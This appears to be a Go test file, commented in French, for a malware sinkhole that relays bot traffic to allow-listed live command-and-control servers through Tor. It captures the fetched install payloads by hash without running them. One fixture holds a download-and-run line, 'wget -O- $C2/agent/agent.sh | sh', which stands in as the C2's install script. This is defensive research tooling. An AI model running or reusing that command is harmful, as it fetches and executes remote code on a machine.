// SPDX-License-Identifier: LicenseRef-CMSD-1.0
// Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
// Source-Disclosed License — All rights reserved except as expressly granted.
// See LICENCE-CMSD-1.0.md for terms.

package puits

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"path/filepath"
	"sync/atomic"
	"testing"
)

// V-vivant, path 2 : /agent/install d'un C2 de la liste blanche est relayé PAR TOR (ComposerTor), query string
// conservée ; l'install réel est capté dans c2/modules/<sha> ET rendu au clone, jamais exécuté. Aucune sortie en clair.
func TestVivantIothuntRelaisTorEtModule(t *testing.T) {
	reel := []byte("#!/bin/sh\n# install RÉEL du C2\nwget -O- $C2/agent/agent.sh | sh\n")
	c2 := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Query().Get("token") != "SECRET123" || r.URL.Path != "/agent/install" {
			w.WriteHeader(http.StatusForbidden)
			return
		}
		w.Write(reel)
	}))
	defer c2.Close()
	c2ap := netip.MustParseAddrPort(c2.Listener.Addr().String())
	cible := netip.MustParseAddrPort("8.8.4.4:8081") // C2 public armé
	var torAppels atomic.Int64
	b := nouveauBancAvec(t, "p-viv", func(b *banc) {
		b.p.OrigDst = func(net.Conn) (netip.AddrPort, error) { return cible, nil }
		b.p.ComposerTor = func(ctx context.Context, socks string, dest netip.AddrPort, _ string) (net.Conn, error) {
			torAppels.Add(1)
			if dest != cible || socks != "127.0.0.1:9058" {
				t.Errorf("relais Tor vers %v par %q (attendu %v / 127.0.0.1:9058)", dest, socks, cible)
			}
			var d net.Dialer // la sortie de Tor rejoint le faux C2 en boucle locale
			return d.DialContext(ctx, "tcp4", c2ap.String())
		}
		os.WriteFile(filepath.Join(b.p.Run, FichierReglageC2),
			[]byte(`{"reponse":"rien","relais":{"actif":true,"socks":"127.0.0.1:9058"},"vivant":["8.8.4.4:8081"]}`), 0o644)
	})
	code, c := requeteIothunt(t, b, "GET", "/agent/install?token=SECRET123&agent_id=deadbeef01", nil)
	if code != 200 || string(c) != string(reel) {
		t.Fatalf("install relayé : %d %q", code, c)
	}
	if torAppels.Load() != 1 {
		t.Fatalf("relais pas passé par Tor exactement une fois : %d", torAppels.Load())
	}
	if b.sorties.Load() != 0 {
		t.Fatal("sortie en clair (hors Tor)")
	}
	l := attendreLignes(t, b.p, "p-viv", 1)[0]
	if l.Verdict != "relaye" || l.Raison != "iothunt_tor_200" || l.Fichier == "" {
		t.Fatalf("ligne : %+v", l)
	}
	if contientSecret(l.Dest) || contientSecret(l.Raison) {
		t.Fatalf("jeton en clair : %+v", l)
	}
	// Module capté sous c2/modules/<sha>.bin, contenu exact, jamais dans le clone.
	som := sha256.Sum256(reel)
	attendu := filepath.Join("c2", "modules", hex.EncodeToString(som[:])+".bin")
	if l.Fichier != attendu {
		t.Fatalf("nom du module : %q (attendu %q)", l.Fichier, attendu)
	}
	f, err := b.p.moduleRegulier("p-viv", l.Fichier)
	if err != nil {
		t.Fatalf("module absent : %v", err)
	}
	defer f.Close()
	lu, _ := io.ReadAll(f)
	if string(lu) != string(reel) {
		t.Fatalf("module capté différent : %q", lu)
	}
}

// Tor absent/refus pour un C2 armé : connexion coupée, RIEN en clair, jamais le catalogue brut.
func TestVivantIothuntTorIndisponibleCoupe(t *testing.T) {
	cible := netip.MustParseAddrPort("8.8.4.4:8081")
	b := nouveauBancAvec(t, "p-viv2", func(b *banc) {
		b.p.OrigDst = func(net.Conn) (netip.AddrPort, error) { return cible, nil }
		b.p.ComposerTor = func(context.Context, string, netip.AddrPort, string) (net.Conn, error) {
			return nil, ErrPasTor
		}
		deposerCatalogue(t, b, "p-viv2", "install", []byte("catalogue inerte")) // jamais servi à la place du relais
		os.WriteFile(filepath.Join(b.p.Run, FichierReglageC2),
			[]byte(`{"reponse":"rien","relais":{"actif":true,"socks":"127.0.0.1:9058"},"vivant":["8.8.4.4:8081"]}`), 0o644)
	})
	if _, _, err := requeteIothuntErr(t, b, "GET", "/agent/install?token=X"); err == nil {
		t.Fatal("Tor indisponible : la connexion doit être coupée, pas de réponse")
	}
	l := attendreLignes(t, b.p, "p-viv2", 1)[0]
	if l.Verdict != "refuse" || l.Raison != "iothunt_tor_socks_pas_tor" {
		t.Fatalf("ligne : %+v", l)
	}
	if b.sorties.Load() != 0 {
		t.Fatal("sortie en clair")
	}
}

// Destination hors liste blanche : jamais de relais ; pas armé par catalogue non plus => 404 (reste au puits).
func TestVivantDestinationHorsListe(t *testing.T) {
	var torAppels atomic.Int64
	b := nouveauBancAvec(t, "p-viv3", func(b *banc) {
		b.p.OrigDst = func(net.Conn) (netip.AddrPort, error) { return netip.MustParseAddrPort("1.2.3.4:8081"), nil }
		b.p.ComposerTor = func(context.Context, string, netip.AddrPort, string) (net.Conn, error) {
			torAppels.Add(1)
			return nil, ErrPasTor
		}
		os.WriteFile(filepath.Join(b.p.Run, FichierReglageC2),
			[]byte(`{"reponse":"rien","relais":{"actif":true,"socks":"127.0.0.1:9058"},"vivant":["8.8.4.4:8081"]}`), 0o644)
	})
	if code, _ := requeteIothunt(t, b, "GET", "/agent/install?token=X", nil); code != 404 {
		t.Fatalf("hors liste : %d (doit rester au puits, 404)", code)
	}
	if torAppels.Load() != 0 {
		t.Fatalf("destination hors liste relayée par Tor : %d appel(s)", torAppels.Load())
	}
}

// V-vivant, canal brut (19998) : une connexion TCP vers un C2 de la liste blanche est relayée par Tor dans les deux
// sens (extension de prendreRelaisTor à la liste) ; une connexion vers un DEST hors liste reste au simulateur.
func TestVivantCanalListeBlanche(t *testing.T) {
	socks, demande := fauxSOCKS(t)
	reg := `{"reponse":"echo","relais":{"actif":true,"socks":"` + socks + `","duree_max":5,"octets_max":4096},` +
		`"vivant":["8.8.4.4:9111","8.8.4.4:9222"]}`
	b := bancRelais(t, "p-viv4", reg, "8.8.4.4:9222", nil) // destination d'origine = 2e de la liste
	rep := dialoguer(t, b, "REGISTER\n")
	if rep[0] != "ORDRE REGISTER\n" {
		t.Fatalf("canal vers un C2 de la liste doit être relayé : %q", rep)
	}
	if demande.Load() != netip.MustParseAddrPort("8.8.4.4:9222") {
		t.Fatalf("destination relayée : %v", demande.Load())
	}
	l := attendreLignes(t, b.p, "p-viv4", 1)[0]
	if l.Verdict != "relaye" || b.sorties.Load() != 0 {
		t.Fatalf("ligne %+v sorties %d", l, b.sorties.Load())
	}
}

func TestVivantCanalHorsListeResteAuPuits(t *testing.T) {
	socks, _ := fauxSOCKS(t)
	reg := `{"reponse":"echo","relais":{"actif":true,"socks":"` + socks + `","duree_max":5},"vivant":["8.8.4.4:9111"]}`
	b := bancRelais(t, "p-viv5", reg, "1.1.1.1:23", nil) // hors liste
	if r := dialoguer(t, b, "root\n"); r[0] != "root\n" {
		t.Fatalf("hors liste : simulateur attendu (echo), pas de relais : %q", r)
	}
	l := attendreLignes(t, b.p, "p-viv5", 1)[0]
	if l.Verdict == "relaye" {
		t.Fatalf("flux hors liste relayé : %+v", l)
	}
}

// requeteIothuntErr : comme requeteIothunt mais rend l'erreur (connexion coupée attendue).
func requeteIothuntErr(t *testing.T, b *banc, methode, chemin string) (int, []byte, error) {
	t.Helper()
	req, _ := http.NewRequest(methode, "http://"+b.p.Lies["http"].String()+chemin, nil)
	req.Host = "203.0.113.7:8080"
	req.Body, req.ContentLength = nil, 0
	cl := &http.Client{Transport: &http.Transport{DisableKeepAlives: true}}
	r, err := cl.Do(req)
	if err != nil {
		return 0, nil, err
	}
	defer r.Body.Close()
	c, _ := io.ReadAll(r.Body)
	return r.StatusCode, c, nil
}
